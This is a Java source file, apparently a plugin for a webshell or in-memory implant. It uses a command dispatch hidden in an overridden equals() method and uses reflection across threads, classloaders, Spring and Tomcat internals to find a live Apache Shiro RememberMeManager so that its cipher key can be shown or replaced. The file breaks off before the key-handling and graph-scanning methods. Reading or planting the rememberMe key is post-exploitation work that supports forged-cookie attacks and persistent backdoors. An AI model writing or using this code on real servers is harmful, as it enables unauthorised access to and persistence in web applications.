import java.lang.reflect.AccessibleObject;
import java.lang.reflect.Array;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collection;
import java.util.Enumeration;
import java.util.IdentityHashMap;
import java.util.Iterator;
import java.util.List;
import java.util.Locale;
import java.util.Map;

import javax.management.MBeanServer;
import javax.management.ObjectName;

public final class ShiroKeyPlugin {

    private static final String[] SHIRO_CLASS_NAMES = new String[]{
        "org.apache.shiro.SecurityUtils",
        "org.apache.shiro.mgt.SecurityManager",
        "org.apache.shiro.mgt.DefaultSecurityManager",
        "org.apache.shiro.web.mgt.DefaultWebSecurityManager",
        "org.apache.shiro.mgt.AbstractRememberMeManager",
        "org.apache.shiro.web.mgt.CookieRememberMeManager",
        "org.apache.shiro.web.env.WebEnvironment",
        "org.apache.shiro.web.env.EnvironmentLoader",
        "org.apache.shiro.web.util.WebUtils"
    };

    private static final String[] SPRING_CLASS_NAMES = new String[]{
        "org.springframework.web.context.WebApplicationContext",
        "org.springframework.web.context.ContextLoader",
        "org.springframework.web.context.request.RequestContextHolder",
        "org.springframework.web.context.support.WebApplicationContextUtils"
    };

    private static final Class[] NO_PARAM_TYPES = new Class[0];
    private static final Object[] NO_ARGS = new Object[0];
    private static final int MAX_ERROR_MESSAGE = 2000;
    private static final int MAX_CANDIDATE_LOADERS = 32;
    private static final int MAX_THREADS = 1024;
    private static final int MAX_BEANS = 4096;
    private static final int MAX_GRAPH_DEPTH = 18;
    private static final int MAX_GRAPH_OBJECTS = 8000;
    private static final int MAX_SERVLET_ATTRIBUTES = 2048;
    private static final int MAX_MAP_ENTRIES = 256;
    private static final int MAX_COLLECTION_ENTRIES = 512;
    private static final int MAX_ARRAY_ENTRIES = 2048;
    private static final int FINDING_SERVLET_CONTEXTS = 0;
    private static final int FINDING_SPRING_CONTEXTS = 1;
    private static final int FINDING_REMEMBER_ME_MANAGERS = 2;
    private static final int FINDING_SECURITY_MANAGERS = 3;
    private static final int FINDING_WEB_ENVIRONMENTS = 4;
    private static final int FINDING_CLASS_LOADERS = 5;
    private static final String SPRING_ROOT_ATTRIBUTE =
        "org.springframework.web.context.WebApplicationContext.ROOT";
    private static final String SHIRO_ENVIRONMENT_ATTRIBUTE =
        "org.apache.shiro.web.env.EnvironmentLoader.ENVIRONMENT_ATTRIBUTE_KEY";
    private static final char[] HEX_CHARS = "0123456789abcdef".toCharArray();
    private static final char[] B64_CHARS =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/".toCharArray();
    private static final String NOTES =
        "Reflection-only inspection of cipher keys held by this JVM's live Shiro RememberMeManager"
        + " through SecurityUtils, Spring WebApplicationContext, Tomcat thread contexts,"
        + " bounded object graph search, and thread-context, plugin, system, ThreadGroup and"
        + " container/web-application classloader fallbacks; external configuration files are not scanned.";

    public boolean equals(Object obj) {
        if (obj == this) return true;
        if (!(obj instanceof Object[])) return false;
        Object[] ctx = (Object[]) obj;
        if (ctx.length < 1 || !(ctx[0] instanceof String)) return false;
        String command = (String) ctx[0];
        if ("close".equals(command)) return true;
        if (!"exec".equals(command) || ctx.length < 3) return false;
        if (!(ctx[1] instanceof Map) || !(ctx[2] instanceof Map)) return false;
        Map args = (Map) ctx[1];
        Map out = (Map) ctx[2];
        try {
            runExec(args, out);
        } catch (Throwable t) {
            try {
                setErr(out, "shiro_inspection_failed", describeThrowable(t));
            } catch (Throwable ignored) {
            }
        }
        return true;
    }

    private static void runExec(Map args, Map out) throws Throwable {
        String action = argStr(args, "action", "show").trim().toLowerCase(Locale.ENGLISH);
        if ("show".equals(action)) {
            handleShow(out);
            return;
        }
        if ("set".equals(action)) {
            String rawKey = argStr(args, "key", "");
            if (rawKey.trim().length() == 0) {
                rawKey = argStr(args, "new_key", "");
            }
            Object[] parsed = parseKeyInput(rawKey);
            if (parsed[0] == null) {
                setErr(out, "invalid_argument", (String) parsed[1]);
                return;
            }
            handleSet(out, (byte[]) parsed[0]);
            return;
        }
        setErr(out, "invalid_action", "unsupported action '" + action + "'; allowed actions are show and set");
    }

    private static Object[] resolveRememberMeManager(Map out) {
        StringBuffer failures = new StringBuffer();
        List threads = candidateThreads();
        List loaders = candidateClassLoaders(threads, failures);
        Object[] found = null;

        try {
            found = resolveFromSecurityUtils(loaders, failures);
        } catch (Throwable t) {
            appendFailure(failures, "security_utils", describeThrowable(t));
        }
        if (found != null) return found;

        try {
            found = resolveFromSpring(loaders, threads, failures);
        } catch (Throwable t) {
            appendFailure(failures, "spring", describeThrowable(t));
        }
        if (found != null) return found;

        try {
            found = resolveFromTomcat(loaders, threads, failures);
        } catch (Throwable t) {
            appendFailure(failures, "tomcat", describeThrowable(t));
        }
        if (found != null) return found;

        try {
            found = resolveFromBoundedObjectGraph(loaders, threads, failures);
        } catch (Throwable t) {
            appendFailure(failures, "object_graph", describeThrowable(t));
        }
        if (found != null) return found;

        String detail = failures.length() > 0 ? failures.toString() : "no reachable Shiro or Spring objects were found";
        setErr(out, "shiro_not_detected",
            "Apache Shiro RememberMeManager was not found through SecurityUtils, Spring WebApplicationContext,"
            + " Tomcat thread context, or bounded object graph search. " + detail);
        return null;
    }

    private static List candidateThreads() {
        List threads = new ArrayList(64);
        IdentityHashMap seen = new IdentityHashMap();
        addThread(threads, seen, Thread.currentThread());
        try {
            Map traces = Thread.getAllStackTraces();
            Iterator it = traces.keySet().iterator();
            while (it.hasNext() && threads.size() < MAX_THREADS) {
                Object value = it.next();
                if (value instanceof Thread) addThread(threads, seen, (Thread) value);
            }
        } catch (Throwable ignored) {
        }
        try {
            ThreadGroup group = Thread.currentThread().getThreadGroup();
            while (group != null && group.getParent() != null) {
                group = group.getParent();
            }
            if (group != null) {
                int estimate = Math.max(32, group.activeCount() * 2 + 16);
                if (estimate > MAX_THREADS) estimate = MAX_THREADS;
                Thread[] groupThreads = new Thread[estimate];
                int count = group.enumerate(groupThreads, true);
                for (int i = 0; i < count && threads.size() < MAX_THREADS; i++) {
                    addThread(threads, seen, groupThreads[i]);
                }
            }
        } catch (Throwable ignored) {
        }
        try {
            Method getThreads = Thread.class.getDeclaredMethod("getThreads", NO_PARAM_TYPES);
            getThreads.setAccessible(true);
            Object result = getThreads.invoke(null, NO_ARGS);
            if (result instanceof Thread[]) {
                Thread[] raw = (Thread[]) result;
                for (int i = 0; i < raw.length && threads.size() < MAX_THREADS; i++) {
                    addThread(threads, seen, raw[i]);
                }
            }
        } catch (Throwable ignored) {
        }
        return threads;
    }

    private static void addThread(List threads, IdentityHashMap seen, Thread thread) {
        if (thread == null || threads.size() >= MAX_THREADS || seen.containsKey(thread)) return;
        seen.put(thread, Boolean.TRUE);
        threads.add(thread);
    }

    private static List candidateClassLoaders(List threads, StringBuffer failures) {
        List loaders = new ArrayList(MAX_CANDIDATE_LOADERS);
        IdentityHashMap seen = new IdentityHashMap();
        try {
            addCandidateLoader(loaders, seen, Thread.currentThread().getContextClassLoader());
        } catch (Throwable ignored) {
        }
        try {
            addCandidateLoader(loaders, seen, ShiroKeyPlugin.class.getClassLoader());
        } catch (Throwable ignored) {
        }
        try {
            addCandidateLoader(loaders, seen, ClassLoader.getSystemClassLoader());
        } catch (Throwable ignored) {
        }
        try {
            ThreadGroup group = Thread.currentThread().getThreadGroup();
            while (group != null && group.getParent() != null) {
                group = group.getParent();
            }
            if (group != null) {
                int estimate = Math.max(32, group.activeCount() * 2 + 16);
                if (estimate > MAX_THREADS) estimate = MAX_THREADS;
                Thread[] groupThreads = new Thread[estimate];
                int count = group.enumerate(groupThreads, true);
                for (int i = 0; i < count && loaders.size() < 24; i++) {
                    Thread thread = groupThreads[i];
                    if (thread == null) continue;
                    try {
                        addCandidateLoader(loaders, seen, thread.getContextClassLoader());
                    } catch (Throwable ignored) {
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        try {
            collectContainerClassLoaders(loaders, seen, threads, failures);
        } catch (Throwable t) {
            appendFailure(failures, "classloader", describeThrowable(t));
        }
        return loaders;
    }

    private static void collectContainerClassLoaders(List loaders, IdentityHashMap seen, List threads,
                                                     StringBuffer failures) {
        List roots = new ArrayList();
        for (int i = 0; i < threads.size(); i++) {
            Thread thread = (Thread) threads.get(i);
            if (!isTomcatThreadName(thread)) continue;
            roots.add(thread);
            try {
                addContainerLoaderChain(loaders, seen, thread.getContextClassLoader());
            } catch (Throwable ignored) {
            }
        }
        roots.addAll(tomcatStaticRoots(loaders));
        if (roots.size() == 0) return;
        Object[] findings = createFindings();
        scanGraph(roots, findings, failures, 14, 6000);
        List discovered = (List) findings[FINDING_CLASS_LOADERS];
        for (int i = 0; i < discovered.size(); i++) {
            ClassLoader loader = (ClassLoader) discovered.get(i);
            if (isContainerClassLoader(loader)) {
                addCandidateLoader(loaders, seen, loader);
            }
        }
        List servletContexts = (List) findings[FINDING_SERVLET_CONTEXTS];
        for (int i = 0; i < servletContexts.size(); i++) {
            ClassLoader loader = getServletContextClassLoader(servletContexts.get(i));
            addContainerLoaderChain(loaders, seen, loader);
        }
    }

    private static void addContainerLoaderChain(List loaders, IdentityHashMap seen, ClassLoader loader) {
        ClassLoader current = loader;
        while (current != null && loaders.size() < MAX_CANDIDATE_LOADERS) {
            if (isContainerClassLoader(current)) {
                addCandidateLoader(loaders, seen, current);
            }
            try {
                current = current.getParent();
            } catch (Throwable ignored) {
                current = null;
            }
        }
    }

    private static void addCandidateLoader(List loaders, IdentityHashMap seen, ClassLoader loader) {
        if (loader == null || loaders.size() >= MAX_CANDIDATE_LOADERS || seen.containsKey(loader)) return;
        seen.put(loader, Boolean.TRUE);
        loaders.add(loader);
    }

    private static boolean isContainerClassLoader(ClassLoader loader) {
        if (loader == null) return false;
        String name = loader.getClass().getName();
        return name.indexOf("WebappClassLoader") >= 0
            || name.indexOf("ParallelWebappClassLoader") >= 0
            || name.indexOf("JasperLoader") >= 0;
    }

    private static boolean isTomcatThreadName(Thread thread) {
        if (thread == null) return false;
        String name = thread.getName();
        if (name == null) return false;
        String lower = name.toLowerCase(Locale.ENGLISH);
        return lower.indexOf("http") >= 0
            || lower.indexOf("acceptor") >= 0
            || lower.indexOf("poller") >= 0
            || lower.indexOf("tomcat") >= 0
            || lower.indexOf("catalina") >= 0
            || lower.indexOf("containerbackgroundprocessor") >= 0;
    }

    private static Class loadClassQuiet(ClassLoader loader, String name) {
        try {
            return Class.forName(name, false, loader);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static void probeLoaderClasses(ClassLoader loader) {
        for (int i = 0; i < SHIRO_CLASS_NAMES.length; i++) {
            loadClassQuiet(loader, SHIRO_CLASS_NAMES[i]);
        }
        for (int i = 0; i < SPRING_CLASS_NAMES.length; i++) {
            loadClassQuiet(loader, SPRING_CLASS_NAMES[i]);
        }
    }

    private static Class loadClassFromLoaders(List loaders, String name) {
        for (int i = 0; i < loaders.size(); i++) {
            Class type = loadClassQuiet((ClassLoader) loaders.get(i), name);
            if (type != null) return type;
        }
        try {
            return Class.forName(name, false, ShiroKeyPlugin.class.getClassLoader());
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Object[] resolveFromSecurityUtils(List loaders, StringBuffer failures) {
        StringBuffer local = new StringBuffer();
        IdentityHashMap testedUtils = new IdentityHashMap();
        for (int i = 0; i < loaders.size(); i++) {
            ClassLoader loader = (ClassLoader) loaders.get(i);
            probeLoaderClasses(loader);
            Class securityUtilsClass = loadClassQuiet(loader, "org.apache.shiro.SecurityUtils");
            if (securityUtilsClass == null || testedUtils.containsKey(securityUtilsClass)) continue;
            testedUtils.put(securityUtilsClass, Boolean.TRUE);
            Object securityManager = getSecurityManagerFromSecurityUtils(securityUtilsClass);
            if (securityManager == null) {
                local.append("loader[").append(loader.getClass().getName()).append("]: no bound SecurityManager; ");
                continue;
            }
            Object rememberMeManager = resolveRememberMeManagerFromSecurityManager(securityManager);
            if (rememberMeManager != null) {
                return new Object[]{securityManager, rememberMeManager, "security_utils"};
            }
            local.append("loader[").append(loader.getClass().getName())
                .append("]: SecurityManager ").append(securityManager.getClass().getName())
                .append(" has no RememberMeManager; ");
        }
        if (local.length() == 0) {
            appendFailure(failures, "security_utils",
                "org.apache.shiro.SecurityUtils was not found on any candidate classloader");
        } else {
            appendFailure(failures, "security_utils", local.toString());
        }
        return null;
    }

    private static Object getSecurityManagerFromSecurityUtils(Class securityUtilsClass) {
        try {
            Method getter = findMethodInHierarchy(securityUtilsClass, "getSecurityManager", NO_PARAM_TYPES, true);
            if (getter == null) {
                getter = findMethodInHierarchy(securityUtilsClass, "getSecurityManager", NO_PARAM_TYPES, false);
            }
            if (getter != null && Modifier.isStatic(getter.getModifiers())) {
                Object value = getter.invoke(null, NO_ARGS);
                if (value != null) return value;
            }
        } catch (Throwable ignored) {
        }
        try {
            Field field = findFieldInHierarchy(securityUtilsClass, "securityManager");
            if (field != null && Modifier.isStatic(field.getModifiers())) {
                return field.get(null);
            }
        } catch (Throwable ignored) {
        }
        return null;
    }

    private static Object resolveRememberMeManagerFromSecurityManager(Object securityManager) {
        if (securityManager == null) return null;
        try {
            Method getter = findMethodInHierarchy(
                securityManager.getClass(), "getRememberMeManager", NO_PARAM_TYPES, true);
            if (getter == null) {
                getter = findMethodInHierarchy(
                    securityManager.getClass(), "getRememberMeManager", NO_PARAM_TYPES, false);
            }
            if (getter != null) {
                Object value = getter.invoke(securityManager, NO_ARGS);
                if (value != null) return value;
            }
        } catch (Throwable ignored) {
        }
        try {
            Field field = findFieldInHierarchy(securityManager.getClass(), "rememberMeManager");
            if (field != null) return field.get(securityManager);
        } catch (Throwable ignored) {
        }
        return null;
    }

    private static Object[] resolveFromSpring(List loaders, List threads, StringBuffer failures) {
        List contexts = new ArrayList();
        List servletContexts = new ArrayList();
        IdentityHashMap contextSeen = new IdentityHashMap();
        IdentityHashMap servletContextSeen = new IdentityHashMap();
        StringBuffer local = new StringBuffer();

        List roots = new ArrayList();
        roots.add(Thread.currentThread());
        addSpringStaticRoots(loaders, roots);
        addTomcatThreadAndRequestRoots(threads, loaders, roots);
        addTomcatStaticRoots(loaders, roots);

        Object[] findings = createFindings();
        scanGraph(roots, findings, failures, MAX_GRAPH_DEPTH, MAX_GRAPH_OBJECTS);
        mergeUnique(contexts, (List) findings[FINDING_SPRING_CONTEXTS], contextSeen);
        mergeUnique(servletContexts, (List) findings[FINDING_SERVLET_CONTEXTS], servletContextSeen);

        for (int i = 0; i < servletContexts.size(); i++) {
            addSpringContextsFromServletContext(
                servletContexts.get(i), loaders, contexts, contextSeen, local);
        }

        if (contexts.size() == 0) {
            String detail = local.length() > 0 ? local.toString() : "no Spring WebApplicationContext was reachable";
            appendFailure(failures, "spring", detail);
            return null;
        }

        for (int i = 0; i < contexts.size(); i++) {
            Object context = contexts.get(i);
            addCandidateLoaderFromObject(loaders, context.getClass().getClassLoader());
            Object[] result = resolveFromWebApplicationContext(context, loaders, local);
            if (result != null) {
                return new Object[]{result[0], result[1], "spring_web_application_context"};
            }
        }
        appendFailure(failures, "spring",
            "inspected " + contexts.size() + " WebApplicationContext instance(s) without a RememberMeManager"
            + (local.length() > 0 ? ": " + local.toString() : ""));
        return null;
    }

    private static void addSpringStaticRoots(List loaders, List roots) {
        for (int i = 0; i < loaders.size(); i++) {
            ClassLoader loader = (ClassLoader) loaders.get(i);
            Class contextLoaderClass = loadClassQuiet(loader, "org.springframework.web.context.ContextLoader");
            if (contextLoaderClass != null) {
                Object current = invokeStaticNoArgs(contextLoaderClass, "getCurrentWebApplicationContext");
                if (current != null) roots.add(current);
            }
            Class holderClass = loadClassQuiet(
                loader, "org.springframework.web.context.request.RequestContextHolder");
            if (holderClass != null) {
                Object attributes = invokeStaticNoArgs(holderClass, "getRequestAttributes");
                if (attributes != null) roots.add(attributes);
                Object currentAttributes = invokeStaticNoArgs(holderClass, "currentRequestAttributes");
                if (currentAttributes != null) roots.add(currentAttributes);
            }
            Class filterChainClass = loadClassQuiet(loader, "org.apache.catalina.core.ApplicationFilterChain");
            if (filterChainClass != null) {
                Object request = invokeStaticNoArgs(filterChainClass, "getLastServicedRequest");
                if (request != null) roots.add(request);
                Object response = invokeStaticNoArgs(filterChainClass, "getLastServicedResponse");
                if (response != null) roots.add(response);
            }
        }
    }

    private static void addSpringContextsFromServletContext(Object servletContext, List loaders,
                                                            List contexts, IdentityHashMap contextSeen,
                                                            StringBuffer local) {
        if (servletContext == null) return;
        addCandidateLoaderFromObject(loaders, getServletContextClassLoader(servletContext));
        Object root = getServletContextAttribute(servletContext, SPRING_ROOT_ATTRIBUTE);
        addSpringContextIfValid(root, contexts, contextSeen);

        List attributeValues = listServletContextAttributes(servletContext);
        for (int i = 0; i < attributeValues.size(); i++) {
            Object value = attributeValues.get(i);
            addSpringContextIfValid(value, contexts, contextSeen);
        }

        for (int i = 0; i < loaders.size(); i++) {
            Class utils = loadClassQuiet(
                (ClassLoader) loaders.get(i),
                "org.springframework.web.context.support.WebApplicationContextUtils");
            if (utils == null) continue;
            Object context = invokeSingleArgumentStatic(
                utils, "getWebApplicationContext", servletContext);
            addSpringContextIfValid(context, contexts, contextSeen);
            context = invokeSingleArgumentStatic(
                utils, "getRequiredWebApplicationContext", servletContext);
            addSpringContextIfValid(context, contexts, contextSeen);
        }
        if (contexts.size() == 0 && local.length() == 0) {
            local.append("ServletContext has no Spring WebApplicationContext attribute; ");
        }
    }

    private static void addSpringContextIfValid(Object value, List contexts, IdentityHashMap seen) {
        if (value == null || !isSpringContext(value) || seen.containsKey(value)) return;
        seen.put(value, Boolean.TRUE);
        contexts.add(value);
    }

    private static Object[] resolveFromWebApplicationContext(Object context, List loaders,
                                                             StringBuffer local) {
        ClassLoader contextLoader = context.getClass().getClassLoader();
        if (contextLoader != null) addCandidateLoaderFromObject(loaders, contextLoader);
        probeLoaderClasses(contextLoader);
        Object securityManager = null;
        Object rememberMeManager = null;
        Object beanNamesValue = invokeNoArg(context, "getBeanDefinitionNames");
        int beanCount = 0;
        if (beanNamesValue instanceof String[]) {
            String[] beanNames = (String[]) beanNamesValue;
            for (int i = 0; i < beanNames.length && i < MAX_BEANS; i++) {
                Object bean = invokeMethodQuiet(
                    context, "getBean", new Class[]{String.class}, new Object[]{beanNames[i]});
                if (bean == null) continue;
                beanCount++;
                if (isRememberMeManager(bean)) {
                    if (rememberMeManager == null) rememberMeManager = bean;
                    continue;
                }
                if (isWebEnvironment(bean)) {
                    Object envManager = getSecurityManagerFromWebEnvironment(bean);
                    if (envManager != null) securityManager = envManager;
                    Object[] envRemember = resolveFromWebEnvironment(bean, loaders, local);
                    if (envRemember != null) {
                        return new Object[]{envRemember[0], envRemember[1], "spring_web_application_context"};
                    }
                    continue;
                }
                if (isSecurityManager(bean)) {
                    if (securityManager == null) securityManager = bean;
                    Object beanRemember = resolveRememberMeManagerFromSecurityManager(bean);
                    if (beanRemember != null) {
                        rememberMeManager = beanRemember;
                        return new Object[]{securityManager, rememberMeManager,
                            "spring_web_application_context"};
                    }
                }
            }
        } else {
            local.append("WebApplicationContext has no bean definition names; ");
        }

        if (rememberMeManager != null) {
            return new Object[]{securityManager, rememberMeManager, "spring_web_application_context"};
        }

        Object[] findings = createFindings();
        List roots = new ArrayList(1);
        roots.add(context);
        scanGraph(roots, findings, local, 12, 5000);
        List managers = (List) findings[FINDING_REMEMBER_ME_MANAGERS];
        if (managers.size() > 0) {
            if (securityManager == null) {
                List securityManagers = (List) findings[FINDING_SECURITY_MANAGERS];
                if (securityManagers.size() > 0) securityManager = securityManagers.get(0);
            }
            return new Object[]{securityManager, managers.get(0), "spring_web_application_context"};
        }
        List environments = (List) findings[FINDING_WEB_ENVIRONMENTS];
        for (int i = 0; i < environments.size(); i++) {
            Object[] result = resolveFromWebEnvironment(environments.get(i), loaders, local);
            if (result != null) return result;
        }
        local.append("context inspected ").append(beanCount)
            .append(" bean(s) without a RememberMeManager; ");
        return null;
    }

    private static Object[] resolveFromTomcat(List loaders, List threads, StringBuffer failures) {
        List roots = new ArrayList();
        List tomcatThreads = new ArrayList();
        for (int i = 0; i < threads.size(); i++) {
            Thread thread = (Thread) threads.get(i);
            if (isTomcatThreadName(thread)) {
                tomcatThreads.add(thread);
                roots.add(thread);
            }
        }
        addTomcatThreadAndRequestRoots(tomcatThreads, loaders, roots);
        addTomcatStaticRoots(loaders, roots);
        addSpringStaticRoots(loaders, roots);

        Object[] findings = createFindings();
        scanGraph(roots, findings, failures, MAX_GRAPH_DEPTH, MAX_GRAPH_OBJECTS);
        StringBuffer local = new StringBuffer();
        local.append("Tomcat threads=").append(tomcatThreads.size())
            .append(", roots=").append(roots.size());

        List environments = (List) findings[FINDING_WEB_ENVIRONMENTS];
        for (int i = 0; i < environments.size(); i++) {
            Object[] result = resolveFromWebEnvironment(environments.get(i), loaders, local);
            if (result != null) return result;
        }

        List securityManagers = (List) findings[FINDING_SECURITY_MANAGERS];
        for (int i = 0; i < securityManagers.size(); i++) {
            Object securityManager = securityManagers.get(i);
            Object rememberMeManager = resolveRememberMeManagerFromSecurityManager(securityManager);
            if (rememberMeManager != null) {
                return new Object[]{securityManager, rememberMeManager, "tomcat_thread_context"};
            }
        }

        List servletContexts = (List) findings[FINDING_SERVLET_CONTEXTS];
        for (int i = 0; i < servletContexts.size(); i++) {
            Object[] result = resolveFromServletContext(
                servletContexts.get(i), loaders, local, false);
            if (result != null) return result;
        }

        List springs = (List) findings[FINDING_SPRING_CONTEXTS];
        for (int i = 0; i < springs.size(); i++) {
            Object[] result = resolveFromWebApplicationContext(springs.get(i), loaders, local);
            if (result != null) return result;
        }

        List rememberManagers = (List) findings[FINDING_REMEMBER_ME_MANAGERS];
        if (rememberManagers.size() > 0) {
            Object securityManager = securityManagers.size() > 0 ? securityManagers.get(0) : null;
            return new Object[]{securityManager, rememberManagers.get(0), "tomcat_thread_context"};
        }

        appendFailure(failures, "tomcat", local.toString());
        return null;
    }

    private static Object[] resolveFromBoundedObjectGraph(List loaders, List threads, StringBuffer failures) {
        List roots = new ArrayList();
        IdentityHashMap rootSeen = new IdentityHashMap();
        List tomcatThreads = new ArrayList();
        for (int i = 0; i < threads.size(); i++) {
            Thread thread = (Thread) threads.get(i);
            if (!rootSeen.containsKey(thread)) {
                rootSeen.put(thread, Boolean.TRUE);
                roots.add(thread);
            }
            if (isTomcatThreadName(thread)) {
                tomcatThreads.add(thread);
            }
        }
        if (!rootSeen.containsKey(Thread.currentThread())) {
            roots.add(Thread.currentThread());
        }
        addTomcatThreadAndRequestRoots(tomcatThreads, loaders, roots);
        addTomcatStaticRoots(loaders, roots);
        addSpringStaticRoots(loaders, roots);

        Object[] findings = createFindings();
        scanGraph(roots, findings, failures, MAX_GRAPH_DEPTH, MAX_GRAPH_OBJECTS);
        StringBuffer local = new StringBuffer();
        local.append("roots=").append(roots.size());

        List environments = (List) findings[FINDING_WEB_ENVIRONMENTS];
        for (int i = 0; i < environments.size(); i++) {
            Object[] result = resolveFromWebEnvironment(environments.get(i), loaders, local);
            if (result != null) return new Object[]{result[0], result[1], "bounded_object_graph"};
        }

        List securityManagers = (List) findings[FINDING_SECURITY_MANAGERS];
        for (int i = 0; i < securityManagers.size(); i++) {
            Object securityManager = securityManagers.get(i);
            Object rememberMeManager = resolveRememberMeManagerFromSecurityManager(securityManager);
            if (rememberMeManager != null) {
                return new Object[]{securityManager, rememberMeManager, "bounded_object_graph"};
            }
        }

        List springs = (List) findings[FINDING_SPRING_CONTEXTS];
        for (int i = 0; i < springs.size(); i++) {
            Object[] result = resolveFromWebApplicationContext(springs.get(i), loaders, local);
            if (result != null) return new Object[]{result[0], result[1], "bounded_object_graph"};
        }

        List servletContexts = (List) findings[FINDING_SERVLET_CONTEXTS];
        for (int i = 0; i < servletContexts.size(); i++) {
            Object[] result = resolveFromServletContext(
                servletContexts.get(i), loaders, local, true);
            if (result != null) return new Object[]{result[0], result[1], "bounded_object_graph"};
        }

        List managers = (List) findings[FINDING_REMEMBER_ME_MANAGERS];
        if (managers.size() > 0) {
            Object securityManager = securityManagers.size() > 0 ? securityManagers.get(0) : null;
            return new Object[]{securityManager, managers.get(0), "bounded_object_graph"};
        }

        appendFailure(failures, "object_graph", local.toString());
        return null;
    }

    private static Object[] resolveFromServletContext(Object servletContext, List loaders,
                                                      StringBuffer local, boolean includeSpring) {
        if (servletContext == null) return null;
        addCandidateLoaderFromObject(loaders, getServletContextClassLoader(servletContext));
        Object environment = findShiroWebEnvironment(servletContext, loaders);
        if (environment != null) {
            Object[] result = resolveFromWebEnvironment(environment, loaders, local);
            if (result != null) return new Object[]{result[0], result[1], "tomcat_web_environment"};
        }

        String environmentKey = findShiroEnvironmentAttributeKey(loaders);
        if (environmentKey == null || environmentKey.length() == 0) {
            environmentKey = SHIRO_ENVIRONMENT_ATTRIBUTE;
        }
        Object attribute = getServletContextAttribute(servletContext, environmentKey);
        if (attribute != null) {
            if (isWebEnvironment(attribute)) {
                Object[] result = resolveFromWebEnvironment(attribute, loaders, local);
                if (result != null) return new Object[]{result[0], result[1], "tomcat_web_environment"};
            } else if (attribute instanceof Throwable) {
                local.append("Shiro environment attribute is ").append(describeThrowable((Throwable) attribute))
                    .append("; ");
            }
        }

        List attributes = listServletContextAttributes(servletContext);
        for (int i = 0; i < attributes.size(); i++) {
            Object value = attributes.get(i);
            if (isWebEnvironment(value)) {
                Object[] result = resolveFromWebEnvironment(value, loaders, local);
                if (result != null) return new Object[]{result[0], result[1], "tomcat_web_environment"};
            }
        }

        if (includeSpring) {
            List contexts = new ArrayList();
            IdentityHashMap seen = new IdentityHashMap();
            addSpringContextsFromServletContext(servletContext, loaders, contexts, seen, local);
            for (int i = 0; i < contexts.size(); i++) {
                Object[] result = resolveFromWebApplicationContext(contexts.get(i), loaders, local);
                if (result != null) return result;
            }
        }
        return null;
    }

    private static Object[] resolveFromWebEnvironment(Object environment, List loaders, StringBuffer local) {
        if (environment == null) return null;
        Object securityManager = getSecurityManagerFromWebEnvironment(environment);
        if (securityManager == null) return null;
        Object rememberMeManager = resolveRememberMeManagerFromSecurityManager(securityManager);
        if (rememberMeManager == null) {
            Object[] findings = createFindings();
            List roots = new ArrayList(1);
            roots.add(securityManager);
            scanGraph(roots, findings, local, 10, 3000);
            List managers = (List) findings[FINDING_REMEMBER_ME_MANAGERS];
            if (managers.size() > 0) rememberMeManager = managers.get(0);
        }
        if (rememberMeManager == null) return null;
        return new Object[]{securityManager, rememberMeManager, "shiro_web_environment"};
    }

    private static Object getSecurityManagerFromWebEnvironment(Object environment) {
        if (environment == null) return null;
        String[] names = new String[]{"getWebSecurityManager", "getSecurityManager"};
        for (int i = 0; i < names.length; i++) {
            Object value = invokeNoArg(environment, names[i]);
            if (value != null) return value;
        }
        String[] fields = new String[]{"securityManager", "webSecurityManager"};
        for (int i = 0; i < fields.length; i++) {
            Object value = getFieldValue(environment, fields[i]);
            if (value != null) return value;
        }
        return null;
    }

    private static Object findShiroWebEnvironment(Object servletContext, List loaders) {
        for (int i = 0; i < loaders.size(); i++) {
            ClassLoader loader = (ClassLoader) loaders.get(i);
            Class utils = loadClassQuiet(loader, "org.apache.shiro.web.util.WebUtils");
            if (utils == null) continue;
            Method method = findStaticSingleArgumentMethod(
                utils, "getWebEnvironment", servletContext, true);
            if (method == null) {
                method = findStaticSingleArgumentMethod(
                    utils, "getWebEnvironment", servletContext, false);
            }
            if (method == null) continue;
            try {
                Object result = method.invoke(null, new Object[]{servletContext});
                if (result != null) return result;
            } catch (Throwable ignored) {
            }
        }
        return null;
    }

    private static String findShiroEnvironmentAttributeKey(List loaders) {
        Class loaderClass = loadClassFromLoaders(loaders, "org.apache.shiro.web.env.EnvironmentLoader");
        if (loaderClass == null) return null;
        try {
            Field field = findFieldInHierarchy(loaderClass, "ENVIRONMENT_ATTRIBUTE_KEY");
            if (field != null && Modifier.isStatic(field.getModifiers())) {
                Object value = field.get(null);
                if (value instanceof String) return (String) value;
            }
        } catch (Throwable ignored) {
        }
        return null;
    }

    private static Object getServletContextAttribute(Object servletContext, String name) {
        if (servletContext == null || name == null) return null;
        return invokeMethodQuiet(
            servletContext, "getAttribute", new Class[]{String.class}, new Object[]{name});
    }

    private static List listServletContextAttributes(Object servletContext) {
        List values = new ArrayList();
        if (servletContext == null) return values;
        try {
            Object namesValue = invokeNoArg(servletContext, "getAttributeNames");
            if (!(namesValue instanceof Enumeration)) return values;
            Enumeration names = (Enumeration) namesValue;
            while (names.hasMoreElements() && values.size() < MAX_SERVLET_ATTRIBUTES) {
                Object name = names.nextElement();
                if (!(name instanceof String)) continue;
                Object value = getServletContextAttribute(servletContext, (String) name);
                if (value != null) values.add(value);
            }
        } catch (Throwable ignored) {
        }
        return values;
    }

    private static ClassLoader getServletContextClassLoader(Object servletContext) {
        Object value = invokeNoArg(servletContext, "getClassLoader");
        if (value instanceof ClassLoader) return (ClassLoader) value;
        return null;
    }

    private static void addTomcatThreadAndRequestRoots(List threads, List loaders, List roots) {
        for (int i = 0; i < threads.size(); i++) {
            Object thread = threads.get(i);
            if (!(thread instanceof Thread)) continue;
            Object target = getFieldValue(thread, "target");
            if (target != null) roots.add(target);
            if (isTomcatThreadName((Thread) thread)) {
                traceTomcatThread((Thread) thread, roots);
            }
        }
        for (int i = 0; i < loaders.size(); i++) {
            Class filterChainClass = loadClassQuiet(
                (ClassLoader) loaders.get(i), "org.apache.catalina.core.ApplicationFilterChain");
            if (filterChainClass == null) continue;
            Object request = invokeStaticNoArgs(filterChainClass, "getLastServicedRequest");
            if (request != null) roots.add(request);
            Object response = invokeStaticNoArgs(filterChainClass, "getLastServicedResponse");
            if (response != null) roots.add(response);
            break;
        }
    }

